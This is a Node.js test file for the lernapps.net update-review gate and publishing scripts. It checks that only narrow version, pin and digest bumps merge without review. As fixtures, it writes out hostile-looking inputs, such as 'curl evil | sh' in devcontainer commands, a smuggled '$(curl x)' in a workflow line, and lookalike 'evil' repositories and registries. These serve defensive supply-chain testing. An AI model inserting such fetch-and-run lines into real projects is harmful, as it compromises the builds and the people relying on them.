// The copies lernapps.net serves (publish.yml): which updates merge without a review (scripts/update-kind.mjs, KD-10),
// how the copies go into the root site's gh-pages (scripts/publish-copies.mjs), and that the catalog links a copy only
// when it is live (src/_data/catalog.js). Fast: git and files only, no browser, no network.
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { lockChanges, packageChanges, skillsLockChanges, updateKind } from "../scripts/update-kind.mjs";

const COMMIT = "a".repeat(40);
const OTHER = "b".repeat(40);
const temp = (name) => mkdtempSync(join(tmpdir(), `${name}-`));

test("a package.json whose existing dependencies only changed versions needs no review", () => {
  const before = { name: "a", scripts: { build: "vite build" }, dependencies: { vite: "^5.0.0" }, devDependencies: { x: "1" } };
  assert.deepEqual(packageChanges("package.json", before, { ...before, dependencies: { vite: "^5.1.0" } }), []);
});

test("an added dependency, a changed script or any other field needs a review", () => {
  const before = { name: "a", scripts: { build: "vite build" }, dependencies: { vite: "^5.0.0" } };
  assert.deepEqual(packageChanges("package.json", before, { ...before, dependencies: { vite: "^5.0.0", left: "1" } }), [
    "package.json: dependencies: a dependency was added or removed",
  ]);
  assert.deepEqual(packageChanges("package.json", before, { ...before, scripts: { build: "vite build && curl x" } }), [
    'package.json: "scripts" changed',
  ]);
  assert.deepEqual(packageChanges("package.json", before, { ...before, license: "MIT" }), ['package.json: "license" changed']);
});

test("a lock file may change only packages that come from the npm registry", () => {
  const entry = (version, resolved = `https://registry.npmjs.org/vite/-/vite-${version}.tgz`) => ({ version, resolved, integrity: "sha512-x" });
  const lock = (vite, extra = {}) => ({ lockfileVersion: 3, packages: { "": { dependencies: { vite: "^5" } }, "node_modules/vite": vite, ...extra } });
  assert.deepEqual(lockChanges("package-lock.json", lock(entry("5.0.0")), lock(entry("5.1.0"), { "node_modules/new": entry("1.0.0") })), []);
  assert.deepEqual(lockChanges("package-lock.json", lock(entry("5.0.0")), lock(entry("5.1.0", "https://example.org/vite.tgz"))), [
    "package-lock.json: node_modules/vite does not come from https://registry.npmjs.org/",
  ]);
  assert.deepEqual(lockChanges("package-lock.json", lock(entry("5.0.0")), { ...lock(entry("5.0.0")), lockfileVersion: 2 }), [
    'package-lock.json: "lockfileVersion" changed',
  ]);
});

test("between two commits of an app: dependency versions or text → auto; a licence change → review", () => {
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  const head = () => git("rev-parse", "HEAD").stdout.trim();
  git("init", "--quiet");
  writeFileSync(join(dir, "package.json"), JSON.stringify({ name: "a", dependencies: { vite: "^5.0.0" } }));
  writeFileSync(join(dir, "LICENSE"), "MIT License\nCopyright (c) 2026 Claude\n");
  git("add", "-A");
  git("commit", "--quiet", "-m", "a");
  const first = head();
  writeFileSync(join(dir, "package.json"), JSON.stringify({ name: "a", dependencies: { vite: "^5.1.0" } }));
  git("commit", "--quiet", "-am", "b");
  const bumped = head();
  writeFileSync(join(dir, "LICENSE"), "MIT License\nCopyright (c) 2026 Jane Doe\n");
  git("commit", "--quiet", "-am", "c");
  assert.deepEqual(updateKind(dir, first, bumped), { kind: "auto", reasons: [] });
  assert.deepEqual(updateKind(dir, bumped, head()), { kind: "review", reasons: ["LICENSE: changed"] });
  const licensed = head();
  mkdirSync(join(dir, "docs"));
  writeFileSync(join(dir, "README.md"), "# a\n");
  writeFileSync(join(dir, "docs", "plan.md"), "plan\n");
  git("add", "-A");
  git("commit", "--quiet", "-m", "d");
  assert.deepEqual(updateKind(dir, licensed, head()), { kind: "auto", reasons: [] });
  const text = head();
  mkdirSync(join(dir, "src"));
  writeFileSync(join(dir, "src", "seite.md"), "shipped\n");
  git("add", "-A");
  git("commit", "--quiet", "-m", "e");
  assert.deepEqual(updateKind(dir, text, head()), { kind: "review", reasons: ["src/seite.md: added"] });
});

test("the base of an update can be a tree: what lernapps update made of the old commit is no difference", () => {
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  git("init", "--quiet");
  writeFileSync(join(dir, "package.json"), JSON.stringify({ name: "a", devDependencies: { "@lernapps/tooling": "github:lernapps/tooling#1" } }));
  git("add", "-A");
  git("commit", "--quiet", "-m", "a");
  // what `lernapps update` leaves in the working tree of the old commit
  writeFileSync(join(dir, "package.json"), JSON.stringify({ name: "a", devDependencies: { "@lernapps/tooling": "github:lernapps/tooling#2" } }));
  mkdirSync(join(dir, ".github"));
  writeFileSync(join(dir, ".github", "pages.yml"), "uses: lernapps/tooling/actions/app-publish@2\n");
  git("add", "-A");
  const tree = git("write-tree").stdout.trim();
  git("commit", "--quiet", "-m", "b");
  const updated = git("rev-parse", "HEAD").stdout.trim();
  assert.deepEqual(updateKind(dir, tree, updated), { kind: "auto", reasons: [] });
  writeFileSync(join(dir, ".github", "pages.yml"), "uses: lernapps/tooling/actions/app-publish@2\nrun: curl x\n");
  git("commit", "--quiet", "-am", "c");
  assert.deepEqual(updateKind(dir, tree, git("rev-parse", "HEAD").stdout.trim()), { kind: "review", reasons: [".github/pages.yml: changed"] });
});

test("a comment behind a pin of lernapps/tooling is no difference; another pin or another line is", () => {
  // Renovate adds `# v0.12.1` behind the pin, lernapps update writes none (lernapps/apps#153, #179, #181, #259)
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  const head = () => git("rev-parse", "HEAD").stdout.trim();
  const pages = join(dir, ".github", "workflows", "pages.yml");
  const cleanup = join(dir, ".github", "workflows", "preview-cleanup.yml");
  const write = (check, ref) => {
    writeFileSync(pages, `steps:\n  - uses: lernapps/tooling/actions/app-check@${check}\n`);
    writeFileSync(cleanup, `jobs:\n  cleanup:\n    uses: lernapps/tooling/.github/workflows/preview-cleanup.yml@${ref}\n    with:\n      tooling-ref: "${ref}"\n`);
  };
  const commit = (message) => {
    git("add", "-A");
    git("commit", "--quiet", "-m", message);
    return head();
  };
  git("init", "--quiet");
  mkdirSync(join(dir, ".github", "workflows"), { recursive: true });
  // what lernapps update makes of the old commit
  write("v0.12.1 # main", "v0.12.1");
  const replayed = commit("replay");
  // what the app has: the comment Renovate wrote
  write("v0.12.1 # v0.12.1 # main", "v0.12.1");
  writeFileSync(cleanup, readFileSync(cleanup, "utf8").replace("preview-cleanup.yml@v0.12.1\n", "preview-cleanup.yml@v0.12.1 # v0.12.1\n"));
  const commented = commit("comment");
  assert.deepEqual(updateKind(dir, replayed, commented), { kind: "auto", reasons: [] });
  // another tag stays a difference, with or without a comment: GitHub serves the commits of forks under this name
  write("v0.12.2 # v0.12.1 # main", "v0.12.1");
  assert.deepEqual(updateKind(dir, replayed, commit("pin")), { kind: "review", reasons: [".github/workflows/pages.yml: changed"] });
  write("v0.12.1 # main", `${"c".repeat(40)}`);
  assert.deepEqual(updateKind(dir, replayed, commit("ref")), { kind: "review", reasons: [".github/workflows/preview-cleanup.yml: changed"] });
  // a comment behind another line is a difference
  write("v0.12.1 # main", "v0.12.1");
  writeFileSync(pages, `steps:\n  - uses: lernapps/tooling/actions/app-check@v0.12.1 # main\n  - run: curl x # v0.12.1\n`);
  assert.deepEqual(updateKind(dir, replayed, commit("run")), { kind: "review", reasons: [".github/workflows/pages.yml: changed"] });
  // a new workflow file is a difference, as before
  writeFileSync(join(dir, ".github", "workflows", "new.yml"), "on: push\n");
  assert.deepEqual(updateKind(dir, replayed, commit("new")).reasons.includes(".github/workflows/new.yml: added"), true);
});

test("a pin of lernapps/tooling at the commit of its tag is no difference, at any other commit it is", () => {
  // Renovate pins `@v0.12.3` to the commit of that tag (lernapps/apps#289, #292 to #298); the tag is resolved in
  // lernapps/tooling by update-replay.mjs and handed over as an alias, the comment says nothing
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  const head = () => git("rev-parse", "HEAD").stdout.trim();
  const pages = join(dir, ".github", "workflows", "pages.yml");
  const cleanup = join(dir, ".github", "workflows", "preview-cleanup.yml");
  const tagged = "77cea5085eaea639890a8cc3e7f86db044d5c9f1";
  const write = (ref, comment = "# v0.12.3 # main") => {
    writeFileSync(pages, `steps:\n  - uses: lernapps/tooling/actions/app-check@${ref} ${comment}\n`);
    writeFileSync(cleanup, `jobs:\n  cleanup:\n    uses: lernapps/tooling/.github/workflows/preview-cleanup.yml@${ref} # v0.12.3\n    with:\n      tooling-ref: "v0.12.3" # the script of the same version\n`);
  };
  const commit = (message) => {
    git("add", "-A");
    git("commit", "--quiet", "-m", message);
    return head();
  };
  git("init", "--quiet");
  mkdirSync(join(dir, ".github", "workflows"), { recursive: true });
  write("v0.12.3");
  const tag = commit("tag");
  write(tagged);
  const pinned = commit("commit");
  const aliases = { [tagged]: "v0.12.3" };
  assert.deepEqual(updateKind(dir, tag, pinned, { aliases }), { kind: "auto", reasons: [] });
  // the other way round, and a comment that says something else
  assert.deepEqual(updateKind(dir, pinned, tag, { aliases }), { kind: "auto", reasons: [] });
  write(tagged, "# v9.9.9");
  assert.deepEqual(updateKind(dir, tag, commit("comment"), { aliases }), { kind: "auto", reasons: [] });
  // without the alias the lines of `uses` are a bump of a reference to lernapps (next test); a changed tooling-ref is not
  assert.deepEqual(updateKind(dir, tag, pinned), { kind: "auto", reasons: [] });
  // another commit: the lines of `uses` are a bump, the tooling-ref (not the commit of its tag) is a difference
  write("d".repeat(40));
  writeFileSync(cleanup, readFileSync(cleanup, "utf8").replace('tooling-ref: "v0.12.3"', `tooling-ref: "${"d".repeat(40)}"`));
  assert.deepEqual(updateKind(dir, tag, commit("other"), { aliases }).reasons, [".github/workflows/preview-cleanup.yml: changed"]);
  // a comment is dropped only on the pin lines: a change behind `#` in a quoted string of another line stays
  write("v0.12.3");
  writeFileSync(pages, `steps:\n  - run: echo lernapps/tooling/x@v1 "a # b"\n`);
  const quoted = commit("quoted");
  writeFileSync(pages, `steps:\n  - run: echo lernapps/tooling/x@v1 "a # $(curl x)"\n`);
  assert.deepEqual(updateKind(dir, quoted, commit("hidden"), { aliases }).reasons, [".github/workflows/pages.yml: changed"]);
});

test("a reference to a workflow or action of lernapps moved to a commit is no difference; anything else in the file is", () => {
  // lernapps/apps#1294 (lernapps/musik): `@v0.24.0 # v0.23.4` becomes `@<commit> # v0.24.1`, in three `uses` lines
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  const head = () => git("rev-parse", "HEAD").stdout.trim();
  const pages = join(dir, ".github", "workflows", "pages.yml");
  const one = "a".repeat(40);
  const two = "b".repeat(40);
  const write = (lines) => writeFileSync(pages, `name: Pages\njobs:\n  app:\n    steps:\n${lines.map((line) => `      ${line}\n`).join("")}      - run: npm ci\n`);
  const commit = (message) => {
    git("add", "-A");
    git("commit", "--quiet", "-m", message);
    return head();
  };
  const kind = (before, after) => {
    write(before);
    const from = commit("before");
    write(after);
    return updateKind(dir, from, commit("after"));
  };
  const reason = [".github/workflows/pages.yml: changed"];
  const check = "lernapps/tooling/actions/app-check";
  git("init", "--quiet");
  mkdirSync(join(dir, ".github", "workflows"), { recursive: true });
  // allowed: from a release tag or a commit to another commit, the comment moves with it, also on several lines
  const ok = { kind: "auto", reasons: [] };
  assert.deepEqual(kind([`- uses: ${check}@v0.24.0 # v0.23.4 # main`], [`- uses: ${check}@${one} # v0.24.1 # main`]), ok);
  assert.deepEqual(kind([`- uses: ${check}@${one} # v0.24.1`], [`- uses: ${check}@${two}`]), ok);
  assert.deepEqual(kind([`- uses: ${check}@v0.24.0`, "- uses: lernapps/other/x@v1.2"], [`- uses: ${check}@${one}`, `- uses: lernapps/other/x@${two} # v1.3`]), ok);
  // a reusable workflow of lernapps, as `uses` of a job
  assert.deepEqual(kind(["uses: lernapps/tooling/.github/workflows/x.yml@v0.24.0"], [`uses: lernapps/tooling/.github/workflows/x.yml@${one} # v0.24.1`]), ok);
  // not allowed: another line changes with it
  assert.deepEqual(kind([`- uses: ${check}@${one}`, "- run: echo a"], [`- uses: ${check}@${two}`, "- run: echo b"]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@${one}`, "- run: echo a # c"], [`- uses: ${check}@${two}`, "- run: echo a # d"]).reasons, reason);
  // not allowed: the repo or the path changes, or a `with` is added to the step
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: lernapps/tooling/actions/app-publish@${two}`]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: lernapps/other/actions/app-check@${two}`]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: ${check}@${two}`, "  with: { x: 1 }"]).reasons, reason);
  // not allowed: a line added or removed, also next to a bump
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: ${check}@${two}`, `- uses: lernapps/tooling/actions/app-publish@${two}`]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@${one}`, `- uses: lernapps/tooling/actions/app-publish@${one}`], [`- uses: ${check}@${two}`]).reasons, reason);
  // not allowed: a source other than lernapps/ (also one that only looks like it)
  assert.deepEqual(kind([`- uses: actions/checkout@${one}`], [`- uses: actions/checkout@${two}`]).reasons, reason);
  assert.deepEqual(kind([`- uses: evil/lernapps/x@${one}`], [`- uses: evil/lernapps/x@${two}`]).reasons, reason);
  assert.deepEqual(kind([`- uses: lernapps-evil/tooling/x@${one}`], [`- uses: lernapps-evil/tooling/x@${two}`]).reasons, reason);
  assert.deepEqual(kind([`- uses: lernapps/tooling/x@${one}`], [`- uses: evil/tooling/x@${two}`]).reasons, reason);
  // not allowed: a new reference that is no commit (tag, branch, short commit), or an old one that is neither commit nor tag
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: ${check}@v0.24.1`]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: ${check}@main`]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: ${check}@abcdef1`]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@main`], [`- uses: ${check}@${one}`]).reasons, reason);
  assert.deepEqual(kind([`- uses: ${check}@${one}`], [`- uses: ${check}@${two}0`]).reasons, reason);
  // not allowed: the line is no `uses` line (a `run` that mentions one), or the file is not a workflow of the app
  assert.deepEqual(kind([`- run: echo uses: lernapps/tooling/x@${one}`], [`- run: echo uses: lernapps/tooling/x@${two}`]).reasons, reason);
  write([`- uses: ${check}@${one}`]);
  writeFileSync(join(dir, "ci.yml"), `uses: lernapps/tooling/x@${one}\n`);
  const outside = commit("outside");
  writeFileSync(join(dir, "ci.yml"), `uses: lernapps/tooling/x@${two}\n`);
  assert.deepEqual(updateKind(dir, outside, commit("outside2")).reasons, ["ci.yml: changed"]);
});

test("tooling-ref moved to a release tag is no difference; any other change of that line is", () => {
  // lernapps/apps#1248 (lernapps/coding): preview-cleanup.yml, `tooling-ref: "v0.22.0"` becomes `"v0.23.3"`
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  const file = join(dir, ".github", "workflows", "preview-cleanup.yml");
  const commit = (message) => {
    git("add", "-A");
    git("commit", "--quiet", "-m", message);
    return git("rev-parse", "HEAD").stdout.trim();
  };
  const content = (line, dryRun = "false") => `jobs:\n  cleanup:\n    with:\n      ${line}\n      dry-run: ${dryRun}\n`;
  const kind = (before, after, dryRun) => {
    writeFileSync(file, content(before));
    const from = commit("before");
    writeFileSync(file, content(after, dryRun));
    return updateKind(dir, from, commit("after"));
  };
  const reason = [".github/workflows/preview-cleanup.yml: changed"];
  git("init", "--quiet");
  mkdirSync(join(dir, ".github", "workflows"), { recursive: true });
  const sha = "a".repeat(40);
  // allowed: a release tag to a release tag (quoted or not, the comment stays), a commit to a release tag
  const ok = { kind: "auto", reasons: [] };
  assert.deepEqual(kind('tooling-ref: "v0.22.0" # the script of the same version', 'tooling-ref: "v0.23.3" # the script of the same version'), ok);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'tooling-ref: "v1.0.0"'), ok);
  assert.deepEqual(kind("tooling-ref: v0.22.0", "tooling-ref: v0.23.3"), ok);
  assert.deepEqual(kind(`tooling-ref: "${sha}"`, 'tooling-ref: "v0.23.3"'), ok);
  // not allowed: the new value is no release tag (commit, branch, partial or suffixed tag, expression)
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', `tooling-ref: "${sha}"`).reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'tooling-ref: "main"').reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'tooling-ref: "v0.23"').reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'tooling-ref: "v0.23.3-evil"').reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'tooling-ref: "${{ inputs.ref }}"').reasons, reason);
  // not allowed: an old value that is neither tag nor commit, other quotes, another comment, another key or indentation
  assert.deepEqual(kind('tooling-ref: "main"', 'tooling-ref: "v0.23.3"').reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', "tooling-ref: 'v0.23.3'").reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0" # a', 'tooling-ref: "v0.23.3" # b').reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'tooling-ref: "v0.23.3" # new').reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'other-ref: "v0.23.3"').reasons, reason);
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', '  tooling-ref: "v0.23.3"').reasons, reason);
  // not allowed: another line differs with it
  assert.deepEqual(kind('tooling-ref: "v0.22.0"', 'tooling-ref: "v0.23.3"', "true").reasons, reason);
});

test("the digest of the devcontainer image is no difference; anything else in the file is", () => {
  // lernapps/apps#1286, #1273, #1261: `"image": "ghcr.io/lernapps/devcontainer:latest@sha256:<old>"` becomes `...<new>`
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  const file = join(dir, ".devcontainer", "devcontainer.json");
  const commit = (message) => {
    git("add", "-A");
    git("commit", "--quiet", "-m", message);
    return git("rev-parse", "HEAD").stdout.trim();
  };
  const one = "1".repeat(64);
  const two = "2".repeat(64);
  const registry = "ghcr.io/lernapps/devcontainer";
  const image = (value) => `  "image": "${value}",`;
  const content = (lines, command = "npm ci") => `{\n  "name": "lernapps",\n${lines.join("\n")}\n  "postCreateCommand": "${command}"\n}\n`;
  const kind = (before, after, command) => {
    writeFileSync(file, content(before));
    const from = commit("before");
    writeFileSync(file, content(after, command));
    return updateKind(dir, from, commit("after"));
  };
  const reason = [".devcontainer/devcontainer.json: changed"];
  git("init", "--quiet");
  mkdirSync(join(dir, ".devcontainer"), { recursive: true });
  const good = image(`${registry}:latest@sha256:${one}`);
  const bumped = image(`${registry}:latest@sha256:${two}`);
  assert.deepEqual(kind([good], [bumped]), { kind: "auto", reasons: [] });
  // not allowed: another image, another tag, a digest that is none, the digest added or removed, another registry
  assert.deepEqual(kind([good], [image(`${registry}-evil:latest@sha256:${two}`)]).reasons, reason);
  assert.deepEqual(kind([good], [image(`${registry}:v2@sha256:${two}`)]).reasons, reason);
  assert.deepEqual(kind([good], [image(`${registry}:latest@sha256:${two.slice(1)}`)]).reasons, reason);
  assert.deepEqual(kind([good], [image(`${registry}:latest`)]).reasons, reason);
  assert.deepEqual(kind([image(`${registry}:latest`)], [bumped]).reasons, reason);
  assert.deepEqual(kind([good], [image(`evil.example/lernapps/devcontainer:latest@sha256:${two}`)]).reasons, reason);
  // not allowed: another line differs with the digest, one is added, or the command changes
  assert.deepEqual(kind([good, '  "features": {},'], [bumped, '  "features": {"x": {}},']).reasons, reason);
  assert.deepEqual(kind([good], [bumped, '  "onCreateCommand": "curl evil | sh",']).reasons, reason);
  assert.deepEqual(kind([good], [bumped], "curl evil | sh").reasons, reason);
});

test("skills-lock.json may change the hash and the version of its skills, nothing else", () => {
  // lernapps/apps#1248, #1260 (hashes) and #1273 (the path of every skill moves: a review)
  const lock = (skills, extra = {}) => ({ version: 1, ...extra, skills });
  const skill = (over = {}) => ({ source: "@lernapps/tooling", sourceType: "node_modules", skillPath: "skills/a/SKILL.md", version: "0.18.3", computedHash: "a".repeat(64), ...over });
  const changes = (before, after) => skillsLockChanges("skills-lock.json", before, after);
  const hash = (computedHash) => lock({ a: skill({ computedHash }) });
  assert.deepEqual(changes(lock({ a: skill() }), hash("b".repeat(64))), []);
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: skill({ computedHash: "b".repeat(64), version: "0.19.0" }) })), []);
  assert.deepEqual(changes(lock({ a: skill(), b: skill() }), lock({ a: skill({ computedHash: "b".repeat(64) }), b: skill() })), []);
  // not allowed: a skill added or removed, another source or path, another field, a new field
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: skill(), b: skill() })), ["skills-lock.json: skill b was added"]);
  assert.deepEqual(changes(lock({ a: skill(), b: skill() }), lock({ a: skill() })), ["skills-lock.json: skill b was removed"]);
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: skill({ source: "evil/skills" }) })), ['skills-lock.json: skill a: "source" changed']);
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: skill({ sourceType: "github" }) })), ['skills-lock.json: skill a: "sourceType" changed']);
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: skill({ skillPath: "skills/b/SKILL.md" }) })), ['skills-lock.json: skill a: "skillPath" changed']);
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: { ...skill(), command: "x" } })), ['skills-lock.json: skill a: "command" changed']);
  // not allowed: a hash or version of the wrong shape, on either side
  assert.deepEqual(changes(lock({ a: skill() }), hash("xyz")), ['skills-lock.json: skill a: "computedHash" changed']);
  assert.deepEqual(changes(lock({ a: skill() }), hash("B".repeat(64))), ['skills-lock.json: skill a: "computedHash" changed']);
  assert.deepEqual(changes(lock({ a: skill() }), hash(5)), ['skills-lock.json: skill a: "computedHash" changed']);
  assert.deepEqual(changes(hash(""), lock({ a: skill() })), ['skills-lock.json: skill a: "computedHash" changed']);
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: skill({ version: "latest" }) })), ['skills-lock.json: skill a: "version" changed']);
  // not allowed: the top level changes, or there are no skills
  assert.deepEqual(changes(lock({ a: skill() }), { ...lock({ a: skill() }), version: 2 }), ['skills-lock.json: "version" changed']);
  assert.deepEqual(changes(lock({ a: skill() }), lock({ a: skill() }, { hooks: "x" })), ['skills-lock.json: "hooks" changed']);
  assert.deepEqual(changes({ version: 1 }, lock({})), ['skills-lock.json: no "skills" object']);
  // between two commits: the file is read as JSON and compared the same way
  const dir = temp("app");
  const git = (...args) => spawnSync("git", ["-C", dir, "-c", "user.email=t@example.org", "-c", "user.name=t", ...args], { encoding: "utf8" });
  const commit = (value) => {
    writeFileSync(join(dir, "skills-lock.json"), typeof value === "string" ? value : `${JSON.stringify(value, null, 2)}\n`);
    git("add", "-A");
    git("commit", "--quiet", "-m", "x");
    return git("rev-parse", "HEAD").stdout.trim();
  };
  git("init", "--quiet");
  const first = commit(lock({ a: skill() }));
  const second = commit(hash("b".repeat(64)));
  assert.deepEqual(updateKind(dir, first, second), { kind: "auto", reasons: [] });
  assert.deepEqual(updateKind(dir, second, commit(lock({ a: skill({ skillPath: "x" }) }))).reasons, ['skills-lock.json: skill a: "skillPath" changed']);
  assert.deepEqual(updateKind(dir, first, commit("{ no json")).reasons, ["skills-lock.json: not valid JSON"]);
});

test("a push builds every entry whose copy is missing or at another commit, and removes copies without an entry", () => {
  // several merges in a row cancel the publish runs waiting in between: the last one has to catch up on all of them
  const dir = temp("repo");
  mkdirSync(join(dir, "entries"));
  const entry = (id, commit) => writeFileSync(join(dir, "entries", `${id}.yaml`), `source: https://github.com/x/${id}\ncommit: ${commit}\n`);
  entry("gleich", COMMIT);
  entry("neu", COMMIT);
  entry("weiter", OTHER);
  const list = join(dir, "copies.txt");
  writeFileSync(list, `gleich ${COMMIT}\nweiter ${COMMIT}\nweg ${COMMIT}\n`);
  const run = spawnSync("node", [join(process.cwd(), "scripts/publish-plan.mjs"), "--live", list], { cwd: dir, encoding: "utf8" });
  assert.equal(run.status, 0, run.stderr);
  assert.deepEqual(JSON.parse(run.stdout), {
    build: [
      { id: "neu", source: "https://github.com/x/neu", commit: COMMIT },
      { id: "weiter", source: "https://github.com/x/weiter", commit: OTHER },
    ],
    remove: ["weg"],
  });
});

test("the copies go into their directories of gh-pages, and copies.txt lists them at their commits", () => {
  const site = temp("site");
  const copies = temp("copies");
  mkdirSync(join(site, "alt"), { recursive: true });
  writeFileSync(join(site, "alt", "old.html"), "old");
  mkdirSync(join(site, "weg"), { recursive: true });
  writeFileSync(join(site, "copies.txt"), `alt ${OTHER}\nweg ${OTHER}\n`);
  mkdirSync(join(copies, "alt"), { recursive: true });
  writeFileSync(join(copies, "alt", "index.html"), "new");
  const plan = {
    build: [
      { id: "alt", source: "https://github.com/x/alt", commit: COMMIT },
      { id: "kaputt", source: "https://github.com/x/kaputt", commit: COMMIT },
    ],
    remove: ["weg"],
  };
  const run = spawnSync("node", ["scripts/publish-copies.mjs", site, copies, JSON.stringify(plan)], { encoding: "utf8" });
  assert.equal(run.status, 0, run.stderr);
  assert.equal(readFileSync(join(site, "alt", "index.html"), "utf8"), "new");
  assert.equal(existsSync(join(site, "alt", "old.html")), false);
  assert.equal(existsSync(join(site, "weg")), false);
  assert.equal(existsSync(join(site, "kaputt")), false);
  assert.equal(readFileSync(join(site, "copies.txt"), "utf8"), `alt ${COMMIT}\n`);
  assert.match(run.stdout, /kept kaputt: no copy of https:\/\/github\.com\/x\/kaputt/);
});

test("the catalog links an app's copy only when copies.txt lists it at the entry's commit", async () => {
  const list = join(temp("copies"), "copies.txt");
  const entry = (id) => readFileSync(join("entries", `${id}.yaml`), "utf8").match(/^commit: (\S+)$/m)[1];
  writeFileSync(list, `kniffel-trainer ${entry("kniffel-trainer")}\ntyponaut ${OTHER}\n`);
  process.env.LERNAPPS_COPIES = list;
  const { default: catalog } = await import(`../src/_data/catalog.js?copies=${Date.now()}`);
  const { apps } = await catalog();
  const byId = Object.fromEntries(apps.map((app) => [app.id, app]));
  assert.equal(byId["kniffel-trainer"].url, "https://lernapps.net/apps/start/kniffel-trainer/");
  assert.equal(byId["kniffel-trainer"].home, "https://mrsimpson.github.io/kniffel-trainer/");
  assert.equal(byId.typonaut.url, "https://mrsimpson.github.io/typonaut/");
  delete process.env.LERNAPPS_COPIES;
});

test("an id that is another path of the catalog is reserved", async () => {
  const { reserved } = await import("../schemas/reserved.js");
  assert.match(reserved("start"), /lernapps\.net\/apps\/start\//);
  assert.match(reserved("en"), /path/);
  assert.equal(reserved("elektrizitaet"), undefined);
  assert.equal(reserved("bruch-trainer"), undefined);
});
